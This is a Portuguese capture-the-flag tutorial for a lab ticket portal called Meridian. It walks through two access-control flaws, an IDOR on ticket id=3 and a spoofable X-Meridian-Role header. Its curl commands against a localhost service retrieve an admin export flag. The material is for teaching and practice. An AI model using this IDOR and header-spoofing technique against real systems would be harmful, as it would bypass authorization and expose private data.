# Tutorial — Nível 1: Portal Meridian (Web & Controle de Acesso)

O portal de chamados Meridian expõe duas falhas clássicas de controle de acesso: consulta por ID sem filtro de propriedade (`IDOR`) e autorização baseada em cabeçalho HTTP controlável pelo cliente.

## Fluxo de Resolução

```mermaid
flowchart LR
    A[GET /tickets] --> B[Listar apenas tickets não-admin]
    B --> C[GET /tickets?id=3]
    C --> D[Confirmar ticket admin restrito]
    D --> E[GET /admin/export com X-Meridian-Role: auditor]
    E --> F[Capturar flag1.txt]
```

## Passo a Passo

1. Confira a listagem normal (guarda negativa):

```sh
curl -s http://127.0.0.1:8081/tickets
```

2. Teste o acesso direto ao objeto `id=3`:

```sh
curl -s "http://127.0.0.1:8081/tickets?id=3"
```

3. Sem o cabeçalho privilegiado, `/admin/export` retorna `403`. Com o cabeçalho `X-Meridian-Role: auditor`, a exportação retorna a `flag1`:

```sh
curl -s -H "X-Meridian-Role: auditor" http://127.0.0.1:8081/admin/export
```
